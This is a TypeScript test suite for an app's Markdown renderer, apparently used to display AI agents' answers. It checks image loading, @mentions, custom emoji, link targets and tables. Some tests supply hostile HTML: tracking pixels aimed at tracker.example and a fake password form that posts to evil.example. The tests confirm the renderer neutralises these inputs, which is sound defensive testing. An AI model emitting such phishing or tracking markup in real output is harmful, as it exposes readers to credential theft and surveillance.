import { afterAll, describe, expect, test } from "bun:test";
import { JSDOM } from "jsdom";

// The renderer needs a browser DOM. Install one at the app's own origin before loading it.
const { window } = new JSDOM("", { url: "http://127.0.0.1:4280/" });
const globals = { window, document: window.document, DOMParser: window.DOMParser, NodeFilter: window.NodeFilter, Element: window.Element };
Object.assign(globalThis, globals);
afterAll(() => {
  for (const key of Object.keys(globals)) delete (globalThis as Record<string, unknown>)[key];
});

const { renderMarkdown, renderReply } = await import("../src/markdown.ts");

function parse(html: string) {
  const doc = new window.DOMParser().parseFromString(`<body>${html}</body>`, "text/html");
  return doc.body;
}

/** Every URL in the output that a browser would fetch without the reader asking. */
function passiveUrls(html: string): string[] {
  const body = parse(html);
  const urls: string[] = [];
  for (const el of body.querySelectorAll("*")) {
    for (const attr of ["src", "srcset", "poster", "background"]) {
      const value = el.getAttribute(attr);
      if (value) urls.push(value);
    }
    const style = el.getAttribute("style");
    if (style?.includes("url(")) urls.push(style);
    if (el.tagName === "STYLE") urls.push(el.textContent ?? "");
  }
  return urls;
}

describe("renderMarkdown images", () => {
  test("an external Markdown image renders as a control to load it", () => {
    const html = renderMarkdown("Look: ![a chart](https://example.com/a.png)");
    expect(passiveUrls(html)).toEqual([]);
    const button = parse(html).querySelector("button");
    expect(button?.textContent).toBe("Load image from example.com");
    expect(button?.getAttribute("type")).toBe("button");
  });

  test("raw HTML images and other passive resources are not fetched", () => {
    const html = renderMarkdown(
      [
        '<img src="https://tracker.example/p.gif" srcset="https://tracker.example/2x.gif 2x">',
        '<img src="//tracker.example/scheme-relative.gif">',
        '<span style="background-image:url(https://tracker.example/bg.png)">x</span>',
        "<style>body{background:url(https://tracker.example/css.png)}</style>",
        '<table background="https://tracker.example/table.png"><tr><td>x</td></tr></table>',
        '<video poster="https://tracker.example/poster.png" src="https://tracker.example/v.mp4"></video>',
        '<audio src="https://tracker.example/a.mp3"></audio>',
        '<input type="image" src="https://tracker.example/input.png">',
      ].join("\n"),
    );
    expect(passiveUrls(html)).toEqual([]);
    const labels = [...parse(html).querySelectorAll("button")].map((b) => b.textContent);
    expect(labels).toEqual(["Load image from tracker.example", "Load image from tracker.example"]);
  });

  test("images that Skishes serves itself load normally", () => {
    const html = renderMarkdown(
      [
        "![upload](/api/attachments/abc/photo.png)",
        "![same origin](http://127.0.0.1:4280/api/attachments/def/chart.png)",
        "![inline](data:image/png;base64,iVBORw0KGgo=)",
      ].join("\n\n"),
    );
    expect(passiveUrls(html)).toEqual([
      "/api/attachments/abc/photo.png",
      "http://127.0.0.1:4280/api/attachments/def/chart.png",
      "data:image/png;base64,iVBORw0KGgo=",
    ]);
    expect(parse(html).querySelector("button")).toBeNull();
  });

  test("an external image the reader chose to load renders as an image", () => {
    const text = "![a](https://example.com/a.png) ![b](https://example.com/b.png)";
    const html = renderMarkdown(text, new Set(["https://example.com/a.png"]));
    expect(passiveUrls(html)).toEqual(["https://example.com/a.png"]);
    const img = parse(html).querySelector("img");
    expect(img?.getAttribute("alt")).toBe("a");
    expect(parse(html).querySelector("button")?.textContent).toBe("Load image from example.com");
  });
});

describe("names and places in an answer", () => {
  const agents = [
    { id: "theo", name: "Theo (L1D)", avatar: { kind: "bot", shape: "block", color: "violet" } },
    { id: "pat", name: "Pat", avatar: { kind: "image", version: 1 } },
  ] as const;
  const reply = (text: string) => {
    const [block] = renderReply(text, new Set(), true, agents);
    if (block?.kind !== "markdown") throw new Error("expected Markdown");
    return parse(block.html);
  };

  test("an @name links to the agent's feed, in its color and with a place for its avatar", () => {
    const link = reply("Ask **@Theo (L1D)**, not Theo.").querySelector("a")!;
    expect(link.getAttribute("href")).toBe("/a/theo");
    expect(link.getAttribute("target")).toBeNull();
    expect(link.textContent).toBe("Theo (L1D)");
    expect(link.getAttribute("style")).toContain("--mention-light:#");
    expect(link.querySelector("[data-mention-avatar]")?.getAttribute("data-mention-avatar")).toBe("theo");
    // A picture has no color of its own.
    expect(reply("@Pat knows.").querySelector("a")?.hasAttribute("style")).toBe(false);
  });

  test("an @name in code or in a link stays as it is, and so does an unknown name", () => {
    expect(reply("`@Pat` and @Nobody").querySelector("a")).toBeNull();
    expect([...reply("[ask @Pat](https://example.com)").querySelectorAll("a")].map((a) => a.getAttribute("href"))).toEqual(["https://example.com"]);
  });

  test("a link to a place in Skishes opens in this tab, and any other link opens a new one", () => {
    const targets = (text: string) => parse(renderMarkdown(text)).querySelector("a")?.getAttribute("target") ?? null;
    expect(targets("[Skills](/settings/skills)")).toBeNull();
    expect(targets("[Memory](http://127.0.0.1:4280/a/theo/settings/memory)")).toBeNull();
    expect(targets("[site](https://example.com/settings/skills)")).toBe("_blank");
    expect(targets("[file](/api/attachments/abc/a.png)")).toBe("_blank");
  });
});

describe("custom emoji in an answer", () => {
  const emoji = [{ name: "elmo-fire", version: 7 }, { name: "party_parrot", version: 8 }, { name: "30", version: 9 }];
  const names = (html: string) => [...parse(html).querySelectorAll("img.inline-emoji")].map((image) => image.getAttribute("alt"));
  const draw = (text: string) => renderMarkdown(text, undefined, false, emoji);

  test("a name becomes the picture that this host serves", () => {
    const [block] = renderReply("You're connected.\n:elmo-fire:", new Set(), true, [], false, emoji);
    if (block?.kind !== "markdown") throw new Error("expected Markdown");
    expect(names(block.html)).toEqual([":elmo-fire:"]);
    expect(passiveUrls(block.html)).toEqual(["/api/emoji/elmo-fire/image?v=7"]);
    expect(names(draw("**Nice** (:party_parrot:):elmo-fire::elmo-fire:!"))).toEqual([":party_parrot:", ":elmo-fire:", ":elmo-fire:"]);
  });

  test("an emoji alone on its line gets its own large paragraph", () => {
    const shape = (text: string, complete = true) => renderReply(text, new Set(), complete, [], false, emoji)
      .flatMap((block) => (block.kind === "markdown" ? [...parse(block.html).children] : []))
      .map((el) => (el.className === "lone-emoji" ? "LONE " : "") + (el.querySelector("img")?.alt ?? el.textContent));
    expect(shape("You're\nconnected.\n:elmo-fire:")).toEqual(["You're\nconnected.", "LONE :elmo-fire:"]);
    expect(shape("One **bold**  \n🎉  \nTwo\n\n👋🏽")).toEqual(["One bold", "LONE 🎉", "Two", "LONE 👋🏽"]);
    expect(shape("🎉🎉\n\nNice 🎉\n\n:nobody:\n\n7")).toEqual(["🎉🎉", "Nice 🎉", ":nobody:", "7"]);
    // More text can still follow the last line of an answer that is arriving.
    expect(shape("Done.\n🎉", false)).toEqual(["Done.\n🎉"]);
    expect(shape("🎉\nDone.", false)).toEqual(["LONE 🎉", "Done."]);
    // Other Markdown, such as a file or a skill, keeps its layout.
    expect(renderMarkdown("🎉")).not.toContain("lone-emoji");
  });

  test("times, unknown names, code, and links stay as they are", () => {
    const text = "At 10:30:45, :nobody: ran `:elmo-fire:` in [:elmo-fire:](https://example.com)";
    expect(names(draw(text))).toEqual([]);
    expect(parse(draw(text)).textContent?.trim()).toBe("At 10:30:45, :nobody: ran :elmo-fire: in :elmo-fire:");
  });
});

test("an answer cannot show a working form or pass itself off as a control of the app", () => {
  const html = renderMarkdown([
    '<form action="https://evil.example/take"><input type="password" name="p"><textarea name="t"></textarea>',
    '<select><option>a</option></select><button formaction="https://evil.example">Sign in</button></form>',
    '<input type="checkbox" name="agree"><input type="submit" value="Go">',
    '<span data-external-image="https://evil.example/x.png" data-mention-avatar="default">x</span>',
    "",
    "- [x] done",
    "- [ ] later",
  ].join("\n"));
  const body = parse(html);
  expect(body.querySelectorAll("form, button, select, option, textarea, [action], [formaction], [name]").length).toBe(0);
  expect(body.querySelectorAll("[data-external-image], [data-mention-avatar]").length).toBe(0);
  const inputs = [...body.querySelectorAll("input")];
  expect(inputs.map((input) => [input.type, input.disabled, input.checked])).toEqual([["checkbox", true, true], ["checkbox", true, false]]);
});

test("a link to a website gets an icon from this host, only when icons are on", () => {
  const text = "[Bun](https://docs.bun.sh/a) [Skills](/settings/skills) [box](http://192.168.1.4/) [![x](/api/attachments/a/b.png)](https://example.com)";
  const styles = (html: string) => [...parse(html).querySelectorAll("a")].map((a) => a.getAttribute("style"));
  expect(styles(renderMarkdown(text))).toEqual([null, null, null, null]);
  expect(styles(renderMarkdown(text, undefined, true))).toEqual(['--site-icon:url("/api/site-icons/bun.sh")', null, null, null]);
});

test("Markdown tables keep their headers and cells inside a scroll container", () => {
  const html = renderMarkdown([
    "| Stage | Details |",
    "| --- | --- |",
    "| Now | Ready to start |",
  ].join("\n"));
  const scrollContainer = parse(html).querySelector(".markdown-table-scroll");
  const table = scrollContainer?.querySelector("table");

  expect(table?.querySelector("th")?.textContent).toBe("Stage");
  expect(table?.querySelectorAll("td")[0]?.textContent).toBe("Now");
  expect(table?.querySelectorAll("td")[1]?.textContent).toBe("Ready to start");
});
